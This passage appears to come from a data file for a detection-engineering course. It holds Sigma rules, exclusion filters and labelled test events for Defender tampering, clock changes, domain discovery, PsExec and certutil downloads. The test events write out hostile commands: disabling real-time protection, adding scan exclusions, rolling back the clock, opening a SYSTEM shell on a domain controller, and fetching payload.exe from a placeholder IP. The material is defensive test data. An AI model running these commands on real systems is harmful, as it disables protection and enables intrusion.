  {"_expect": false, "_note": "An administrator turns real-time monitoring back on after a test", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -c Set-MpPreference -DisableRealtimeMonitoring $false"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`aliases-prefixes-and-exclusions`,text:`Aliases, prefixes and exclusions`},title:`Defender protection disabled or excluded`,rule:`title: Defender protection disabled or excluded
id: 5c8e1f47-2a9d-4b36-9e71-0d3a6f8b2c14
logsource:
  product: windows
  category: process_creation
detection:
  selection_cmdlet:
    CommandLine|contains:
      - 'Set-MpPreference'
      - 'Add-MpPreference'
  selection_disable:
    CommandLine|re|i: '-(DisableRealtime[a-z]*|drtm|DisableBehavior[a-z]*|dbm|DisableIOAV[a-z]*|DisableScriptScan[a-z]*|dscrptsc)[ :]+(\\$true|1)'
  selection_exclusion:
    CommandLine|contains: '-Exclusion'
  condition: selection_cmdlet and (selection_disable or selection_exclusion)
level: high
`,pipelines:[],filters:[`title: Configuration Manager sets the backup exclusion
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 5c8e1f47-2a9d-4b36-9e71-0d3a6f8b2c14 # Defender protection disabled or excluded
  selection:
    ParentImage: 'C:\\Windows\\CCM\\CcmExec.exe'
    CommandLine: 'powershell.exe -c Add-MpPreference -ExclusionPath D:\\ContosoBackup\\Data'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker turns off real-time monitoring with the full parameter name", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -c Set-MpPreference -DisableRealtimeMonitoring $true"},
  {"_expect": true, "_note": "An attacker turns off real-time monitoring with the drtm alias", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -c Set-MpPreference -drtm 1"},
  {"_expect": true, "_note": "An attacker uses a prefix and the colon form to turn off behaviour monitoring", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -c Set-MpPreference -DisableBehavior:$true"},
  {"_expect": true, "_note": "An attacker excludes the public folder before dropping a payload there", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -c Add-MpPreference -ExclusionPath C:\\\\Users\\\\Public"},
  {"_expect": false, "_note": "An administrator turns real-time monitoring back on after a test", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -c Set-MpPreference -DisableRealtimeMonitoring $false"},
  {"_expect": false, "_note": "Configuration Manager excludes the Contoso backup agent's data folder", "ParentImage": "C:\\\\Windows\\\\CCM\\\\CcmExec.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -c Add-MpPreference -ExclusionPath D:\\\\ContosoBackup\\\\Data"},
  {"_expect": true, "_note": "An attacker with Configuration Manager access pushes an exclusion for a temp folder", "ParentImage": "C:\\\\Windows\\\\CCM\\\\CcmExec.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -c Add-MpPreference -ExclusionPath C:\\\\Windows\\\\Temp"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`backstop-with-defenders-own-log`,text:`Backstop with Defender’s own log`},title:`Defender protection changed`,rule:`title: Defender protection changed
logsource:
  product: windows
  service: windefend
detection:
  selection_rtp:
    EventID: 5001
  selection_config:
    EventID: 5007
    NewValue|contains:
      - '\\Windows Defender\\Exclusions\\'
      - '\\Real-Time Protection\\DisableRealtimeMonitoring'
  condition: 1 of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Defender reports that real-time protection is off", "EventID": 5001},
  {"_expect": true, "_note": "Defender records a new path exclusion written through the registry", "EventID": 5007, "NewValue": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows Defender\\\\Exclusions\\\\Paths\\\\C:\\\\Users\\\\Public = 0x0"},
  {"_expect": false, "_note": "Defender records a signature update setting change", "EventID": 5007, "NewValue": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows Defender\\\\Signature Updates\\\\SignatureUpdateInterval = 0x4"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`defender-on-linux-and-macos`,text:`Defender on Linux and macOS`},title:`Defender weakened with mdatp`,rule:`title: Defender weakened with mdatp
id: d25b8f17-6c0e-4a94-8b3d-f1e79a4c5026
logsource:
  category: process_creation
detection:
  selection_tool:
    CommandLine|contains: 'mdatp '
  selection_off:
    CommandLine|contains:
      - 'real-time-protection'
      - 'behavior-monitoring'
      - 'config cloud '
      - 'network-protection'
      - 'tamper-protection'
  selection_off_value:
    CommandLine|contains:
      - 'disabled'
      - 'audit'
  selection_passive:
    CommandLine|contains|all:
      - 'passive-mode'
      - 'enabled'
  selection_exclusion:
    CommandLine|contains|all:
      - 'exclusion '
      - ' add'
  condition: selection_tool and (all of selection_off* or selection_passive or selection_exclusion)
level: high
`,pipelines:[],filters:[`title: Approved Defender exclusions
logsource:
  category: process_creation
filter:
  rules:
    - d25b8f17-6c0e-4a94-8b3d-f1e79a4c5026 # Defender weakened with mdatp
  selection:
    CommandLine: 'mdatp exclusion folder add --path /var/lib/postgresql'
  condition: not selection
`],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker turns off real-time protection on a Linux server", "Image": "/usr/bin/sudo", "ParentImage": "/usr/bin/bash", "CommandLine": "sudo mdatp config real-time-protection --value disabled", "User": "deploy"},
  {"_expect": true, "_note": "An attacker excludes shared memory", "Image": "/usr/bin/mdatp", "ParentImage": "/usr/bin/bash", "CommandLine": "mdatp exclusion folder add --path /dev/shm", "User": "root"},
  {"_expect": true, "_note": "An attacker loosens tamper protection on a Mac", "Image": "/usr/local/bin/mdatp", "ParentImage": "/bin/zsh", "CommandLine": "mdatp config tamper-protection enforcement-level --value audit", "User": "root"},
  {"_expect": true, "_note": "An attacker switches the agent to passive mode", "Image": "/usr/bin/mdatp", "ParentImage": "/usr/bin/bash", "CommandLine": "mdatp config passive-mode --value enabled", "User": "root"},
  {"_expect": false, "_note": "An administrator turns protection back on", "Image": "/usr/bin/mdatp", "ParentImage": "/usr/bin/bash", "CommandLine": "mdatp config real-time-protection --value enabled", "User": "root"},
  {"_expect": false, "_note": "A monitoring script checks the agent", "Image": "/usr/bin/mdatp", "ParentImage": "/usr/bin/bash", "CommandLine": "mdatp health --field real_time_protection_enabled", "User": "root"},
  {"_expect": false, "_note": "Ansible excludes the PostgreSQL data folder", "Image": "/usr/bin/mdatp", "ParentImage": "/usr/bin/python3.12", "CommandLine": "mdatp exclusion folder add --path /var/lib/postgresql", "User": "root"}
]
`}],"deeper/time-tampering":[{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`security-event-4616`,text:`Security event 4616`},title:`System time changed`,rule:`title: System time changed
id: 3b8f2d6e-91c4-4a7e-b5d2-6e0c1f9a7d43
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4616
  filter_main_w32time:
    ProcessName: 'C:\\Windows\\System32\\svchost.exe'
    SubjectUserSid: 'S-1-5-19'
  condition: selection and not filter_main_w32time
level: medium
`,pipelines:[],filters:[`title: Hypervisor guest tools set the clock
logsource:
  product: windows
  service: security
filter:
  rules:
    - 3b8f2d6e-91c4-4a7e-b5d2-6e0c1f9a7d43 # System time changed
  selection:
    ProcessName:
      - 'C:\\Program Files\\VMware\\VMware Tools\\vmtoolsd.exe'
      - 'C:\\Program Files (x86)\\VMware\\VMware Tools\\vmtoolsd.exe'
      - 'C:\\Windows\\System32\\VBoxService.exe'
      - 'C:\\Windows\\System32\\oobe\\msoobe.exe'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker winds the clock back a day with Set-Date", "EventID": 4616, "Channel": "Security", "ProcessName": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "SubjectUserSid": "S-1-5-21-1004336348-1177238915-682003330-1104", "PreviousTime": "2026-12-18T10:00:02Z", "NewTime": "2026-12-17T10:00:02Z", "Computer": "srv01.contoso.com"},
  {"_expect": true, "_note": "The attacker sets the clock forward again", "EventID": 4616, "Channel": "Security", "ProcessName": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "SubjectUserSid": "S-1-5-21-1004336348-1177238915-682003330-1104", "PreviousTime": "2026-12-17T10:06:40Z", "NewTime": "2026-12-18T10:06:40Z", "Computer": "srv01.contoso.com"},
  {"_expect": false, "_note": "The Windows Time service corrects a small drift", "EventID": 4616, "Channel": "Security", "ProcessName": "C:\\\\Windows\\\\System32\\\\svchost.exe", "SubjectUserSid": "S-1-5-19", "PreviousTime": "2026-12-18T09:00:00.412Z", "NewTime": "2026-12-18T09:00:00.398Z", "Computer": "srv01.contoso.com"},
  {"_expect": false, "_note": "VMware Tools syncs a guest clock after a resume", "EventID": 4616, "Channel": "Security", "ProcessName": "C:\\\\Program Files\\\\VMware\\\\VMware Tools\\\\vmtoolsd.exe", "SubjectUserSid": "S-1-5-18", "PreviousTime": "2026-12-18T08:12:00Z", "NewTime": "2026-12-18T08:41:10Z", "Computer": "srv02.contoso.com"},
  {"_expect": true, "_note": "An attacker runs a tool named vmtoolsd.exe from a temp folder", "EventID": 4616, "Channel": "Security", "ProcessName": "C:\\\\Users\\\\Public\\\\vmtoolsd.exe", "SubjectUserSid": "S-1-5-18", "PreviousTime": "2026-12-18T10:00:00Z", "NewTime": "2026-12-16T10:00:00Z", "Computer": "srv01.contoso.com"}
]
`},{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`clock-commands-in-process-creation`,text:`Clock commands in process creation`},title:`System clock set from the command line`,rule:`title: System clock set from the command line
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    CommandLine|contains:
      - 'Set-Date'
      - ' date '
      - ' time '
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker winds the clock back a day with PowerShell", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "powershell.exe -c \\"Set-Date -Adjust -24:00:00\\""},
  {"_expect": true, "_note": "An attacker sets the date from cmd", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\wbem\\\\WmiPrvSE.exe", "CommandLine": "cmd.exe /c date 12-01-2026"},
  {"_expect": true, "_note": "An attacker syncs the clock to a host they control", "Image": "C:\\\\Windows\\\\System32\\\\net.exe", "OriginalFileName": "net.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "net time \\\\\\\\fs01.example.com /set /y"},
  {"_expect": false, "_note": "A logon script prints the date into its log", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c date /t"},
  {"_expect": false, "_note": "A backup script prints the time", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Backup\\\\run.exe", "CommandLine": "cmd.exe /c time /t"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`excluding-date-t`,text:`Excluding date /t`},title:`System clock set from the command line`,rule:`title: System clock set from the command line
logsource:
  product: windows
  category: process_creation
detection:
  selection_powershell:
    CommandLine|contains: 'Set-Date'
  selection_cmd_img:
    - Image|endswith: '\\cmd.exe'
    - OriginalFileName: 'Cmd.Exe'
  selection_cmd_cli:
    CommandLine|contains:
      - ' date '
      - ' time '
  filter_display:
    CommandLine|contains: '/t'
  selection_net:
    CommandLine|contains|all:
      - ' time '
      - '/set'
  condition: selection_powershell or (all of selection_cmd_* and not filter_display) or selection_net
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker winds the clock back a day with PowerShell", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "powershell.exe -c \\"Set-Date -Adjust -24:00:00\\""},
  {"_expect": true, "_note": "An attacker sets the date from cmd", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\wbem\\\\WmiPrvSE.exe", "CommandLine": "cmd.exe /c date 12-01-2026"},
  {"_expect": true, "_note": "An attacker syncs the clock to a host they control", "Image": "C:\\\\Windows\\\\System32\\\\net.exe", "OriginalFileName": "net.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "net time \\\\\\\\fs01.example.com /set /y"},
  {"_expect": false, "_note": "A logon script prints the date into its log", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c date /t"},
  {"_expect": false, "_note": "A backup script prints the time", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "OriginalFileName": "Cmd.Exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Backup\\\\run.exe", "CommandLine": "cmd.exe /c time /t"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`clock-system-calls-in-auditd`,text:`Clock system calls in auditd`},title:`Linux system clock changed`,rule:`title: Linux system clock changed
id: b16f0e93-5d2a-4c78-8e4f-a90c3d71f5b2
logsource:
  product: linux
  service: auditd
detection:
  selection:
    type: 'SYSCALL'
    key: 'time'
  condition: selection
level: medium
`,pipelines:[],filters:[`title: NTP daemons set the clock
logsource:
  product: linux
  service: auditd
filter:
  rules:
    - b16f0e93-5d2a-4c78-8e4f-a90c3d71f5b2 # Linux system clock changed
  selection:
    exe:
      - '/usr/sbin/chronyd'
      - '/usr/sbin/ntpd'
      - '/usr/lib/systemd/systemd-timesyncd'
  condition: not selection
`],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker sets the clock back a day with date", "type": "SYSCALL", "key": "time", "syscall": "clock_settime", "exe": "/usr/bin/date", "auid": "1003", "uid": "0", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker uses timedatectl, and the daemon makes the call", "type": "SYSCALL", "key": "time", "syscall": "clock_settime", "exe": "/usr/lib/systemd/systemd-timedated", "auid": "4294967295", "uid": "0", "host": "web01.contoso.com"},
  {"_expect": false, "_note": "chrony adjusts the clock", "type": "SYSCALL", "key": "time", "syscall": "adjtimex", "exe": "/usr/sbin/chronyd", "auid": "4294967295", "uid": "114", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker runs a tool named chronyd from /tmp", "type": "SYSCALL", "key": "time", "syscall": "clock_settime", "exe": "/tmp/chronyd", "auid": "1003", "uid": "0", "host": "web01.contoso.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`backward-jumps-in-the-journal`,text:`Backward jumps in the journal`},title:`Clock set back or changed by hand on Linux`,rule:`title: Clock set back or changed by hand on Linux
logsource:
  product: linux
  service: syslog
detection:
  keywords:
    - 'Time jumped backwards, rotating'
    - 'Realtime clock jumped backwards relative to last journal entry'
    - 'Changed local time to'
  condition: keywords
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`lucene`,`loki`],events:`[
  {"_expect": true, "_note": "journald notices the rollback", "host": "web01.contoso.com", "program": "systemd-journald", "message": "Time jumped backwards, rotating."},
  {"_expect": true, "_note": "timedated logs the new time", "host": "web01.contoso.com", "program": "systemd-timedated", "message": "Changed local time to Mon 2026-12-21 10:01:00 UTC"},
  {"_expect": false, "_note": "chrony picks a time source at boot", "host": "web01.contoso.com", "program": "chronyd", "message": "Selected source 192.0.2.123"}
]
`}],filtering:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`filters-for-exclusions`,text:`Filters for exclusions`},title:`Domain admin group enumeration`,rule:`title: Domain admin group enumeration
id: 6d1e2a4b-0c3f-4e8a-9b7d-1f2e3a4b5c6d
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\\net.exe'
      - '\\net1.exe'
  selection_cli:
    CommandLine|contains|all:
      - ' group '
      - 'domain admins'
  condition: all of selection_*
level: medium
`,pipelines:[],filters:[`title: Asset inventory runs discovery commands
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 6d1e2a4b-0c3f-4e8a-9b7d-1f2e3a4b5c6d # Domain admin group enumeration
  selection:
    ParentImage: 'C:\\Program Files\\Contoso\\Inventory\\inventory-agent.exe'
    User: 'CONTOSO\\svc_inventory'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Attacker as jsmith", "Image": "C:\\\\Windows\\\\System32\\\\net.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "User": "CONTOSO\\\\jsmith", "CommandLine": "net group \\"domain admins\\" /domain"},
  {"_expect": false, "_note": "Inventory agent", "Image": "C:\\\\Windows\\\\System32\\\\net.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Inventory\\\\inventory-agent.exe", "User": "CONTOSO\\\\svc_inventory", "CommandLine": "net group \\"Domain Admins\\" /domain"},
  {"_expect": true, "_note": "Stolen service account", "Image": "C:\\\\Windows\\\\System32\\\\net.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "User": "CONTOSO\\\\svc_inventory", "CommandLine": "net group \\"domain admins\\" /domain"}
]
`},{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`wrong-ids-fail-silently`,text:`Wrong IDs fail silently`},title:`Domain trust discovery with nltest`,rule:`title: Domain trust discovery with nltest
id: 8a2b3c4d-5e6f-4a1b-9c2d-3e4f5a6b7c8d
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\nltest.exe'
    CommandLine|contains|windash:
      - '/domain_trusts'
      - '/dclist:'
  condition: selection
level: medium
`,pipelines:[],filters:[`title: Asset inventory runs discovery commands
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 6d1e2a4b-0c3f-4e8a-9b7d-1f2e3a4b5c6d # Domain admin group enumeration
  selection:
    ParentImage: 'C:\\Program Files\\Contoso\\Inventory\\inventory-agent.exe'
    User: 'CONTOSO\\svc_inventory'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Attacker as jsmith", "Image": "C:\\\\Windows\\\\System32\\\\nltest.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "User": "CONTOSO\\\\jsmith", "CommandLine": "nltest /domain_trusts /all_trusts"},
  {"_expect": false, "_note": "Inventory agent", "Image": "C:\\\\Windows\\\\System32\\\\nltest.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Inventory\\\\inventory-agent.exe", "User": "CONTOSO\\\\svc_inventory", "CommandLine": "nltest /domain_trusts"}
]
`},{tutorial:!1,exercise:!0,asks:!0,defaulted:!1,fails:[],section:{id:`tune-without-editing`,text:`Tune without editing`},title:`Psexec Execution`,rule:`title: Psexec Execution
id: 730fc21b-eaff-474b-ad23-90fd265d4988
status: test
description: Detects user accept agreement execution in psexec commandline
author: omkar72
date: 2020-10-30
modified: 2023-02-28
tags:
  - attack.execution
  - attack.lateral-movement
  - attack.t1569
  - attack.t1021
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    - Image|endswith: '\\psexec.exe'
    - OriginalFileName: 'psexec.c'
  condition: selection
falsepositives:
  - Administrative scripts.
level: medium
`,pipelines:[],filters:[`title: Patch orchestration runs PsExec
logsource:
  category: process_creation
  product: windows
filter:
  rules:
    - 730fc21b-eaff-474b-ad23-90fd265d4988 # Psexec Execution (SigmaHQ)
  selection:
    Computer: 'PATCH01'
    User: 'CONTOSO\\svc_patch'
    ParentImage: 'C:\\Program Files\\Contoso\\Patch\\orchestrator.exe'
  condition: not selection
`],targets:[`splunk`,`esql`,`esql@ecs_windows`],events:`[
  {"_expect": true, "_note": "An attacker on jsmith's workstation runs PsExec from Temp against FS01", "Computer": "WS-0142", "User": "CONTOSO\\\\jsmith", "Image": "C:\\\\Users\\\\jsmith\\\\AppData\\\\Local\\\\Temp\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\FS01 -s cmd.exe"},
  {"_expect": true, "_note": "The attacker runs a renamed PsExec copy from ProgramData against FS01", "Computer": "WS-0142", "User": "CONTOSO\\\\jsmith", "Image": "C:\\\\ProgramData\\\\svc.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "svc.exe -accepteula \\\\\\\\FS01 -s cmd.exe"},
  {"_expect": false, "_note": "The patch orchestrator on PATCH01 pushes an install script with PsExec", "Computer": "PATCH01", "User": "CONTOSO\\\\svc_patch", "Image": "C:\\\\Tools\\\\Sysinternals\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Patch\\\\orchestrator.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\WS-0142 -s C:\\\\Patch\\\\install.cmd"},
  {"_expect": false, "_note": "The patch orchestrator on PATCH02 pushes an install script with PsExec", "Computer": "PATCH02", "User": "CONTOSO\\\\svc_patch", "Image": "C:\\\\Tools\\\\Sysinternals\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Patch\\\\orchestrator.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\WS-0187 -s C:\\\\Patch\\\\install.cmd"},
  {"_expect": true, "_note": "An attacker with the stolen patch account opens a shell on DC01", "Computer": "PATCH01", "User": "CONTOSO\\\\svc_patch", "Image": "C:\\\\Tools\\\\Sysinternals\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\DC01 -s cmd.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`the-tuned-filter`,text:`The tuned filter`},title:`Psexec Execution`,rule:`title: Psexec Execution
id: 730fc21b-eaff-474b-ad23-90fd265d4988
status: test
description: Detects user accept agreement execution in psexec commandline
author: omkar72
date: 2020-10-30
modified: 2023-02-28
tags:
  - attack.execution
  - attack.lateral-movement
  - attack.t1569
  - attack.t1021
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    - Image|endswith: '\\psexec.exe'
    - OriginalFileName: 'psexec.c'
  condition: selection
falsepositives:
  - Administrative scripts.
level: medium
`,pipelines:[],filters:[`title: Patch orchestration runs PsExec
logsource:
  category: process_creation
  product: windows
filter:
  rules:
    - 730fc21b-eaff-474b-ad23-90fd265d4988 # Psexec Execution (SigmaHQ)
  selection:
    Computer:
      - 'PATCH01'
      - 'PATCH02'
    User: 'CONTOSO\\svc_patch'
    ParentImage: 'C:\\Program Files\\Contoso\\Patch\\orchestrator.exe'
  condition: not selection
`],targets:[`splunk`,`esql`,`esql@ecs_windows`],events:`[
  {"_expect": true, "_note": "An attacker on jsmith's workstation runs PsExec from Temp against FS01", "Computer": "WS-0142", "User": "CONTOSO\\\\jsmith", "Image": "C:\\\\Users\\\\jsmith\\\\AppData\\\\Local\\\\Temp\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\FS01 -s cmd.exe"},
  {"_expect": true, "_note": "The attacker runs a renamed PsExec copy from ProgramData against FS01", "Computer": "WS-0142", "User": "CONTOSO\\\\jsmith", "Image": "C:\\\\ProgramData\\\\svc.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "svc.exe -accepteula \\\\\\\\FS01 -s cmd.exe"},
  {"_expect": false, "_note": "The patch orchestrator on PATCH01 pushes an install script with PsExec", "Computer": "PATCH01", "User": "CONTOSO\\\\svc_patch", "Image": "C:\\\\Tools\\\\Sysinternals\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Patch\\\\orchestrator.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\WS-0142 -s C:\\\\Patch\\\\install.cmd"},
  {"_expect": false, "_note": "The patch orchestrator on PATCH02 pushes an install script with PsExec", "Computer": "PATCH02", "User": "CONTOSO\\\\svc_patch", "Image": "C:\\\\Tools\\\\Sysinternals\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Patch\\\\orchestrator.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\WS-0187 -s C:\\\\Patch\\\\install.cmd"},
  {"_expect": true, "_note": "An attacker with the stolen patch account opens a shell on DC01", "Computer": "PATCH01", "User": "CONTOSO\\\\svc_patch", "Image": "C:\\\\Tools\\\\Sysinternals\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\DC01 -s cmd.exe"}
]
`}],"labs/engines":[{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`wrong-without-an-error`,text:`Wrong without an error`},title:`Cron service stopped`,rule:`title: Cron service stopped
logsource:
  category: process_creation
  product: linux
detection:
  selection:
    CommandLine|contains: 'systemctl stop cron'
  filter_package:
    ParentCommandLine|contains: 'dpkg'
  condition: selection and not filter_package
level: medium
`,pipelines:[],filters:[],targets:[`esql`,`lucene`],events:`[
  {"_expect": true, "_note": "auditd has no parent command line for this stop", "Image": "/usr/bin/systemctl", "CommandLine": "systemctl stop cron"},
  {"_expect": false, "_note": "A package upgrade stops the service", "Image": "/usr/bin/systemctl", "CommandLine": "systemctl stop cron", "ParentCommandLine": "/bin/sh /var/lib/dpkg/info/cron.prerm upgrade"}
]
`}],testing:[{tutorial:!1,exercise:!0,asks:!0,defaulted:!1,fails:[`kusto@microsoft_xdr`],section:{id:`model-written-rules`,text:`Model-written rules`},title:`Certutil downloads a file`,rule:`title: Certutil downloads a file
tags:
  - attack.command-and-control
  - attack.t1105
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLineArguments|contains|all:
      - 'urlcache'
      - 'http'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`kusto@microsoft_xdr`,`splunk`,`esql`],events:`[
  {"_expect": true, "_note": "An attacker uses certutil to download a payload to the Public folder", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/payload.exe C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": true, "_note": "An attacker downloads with certutil from PowerShell, writing URLCache in capitals", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "certutil -URLCache -f https://198.51.100.20/update.dat update.dat"},
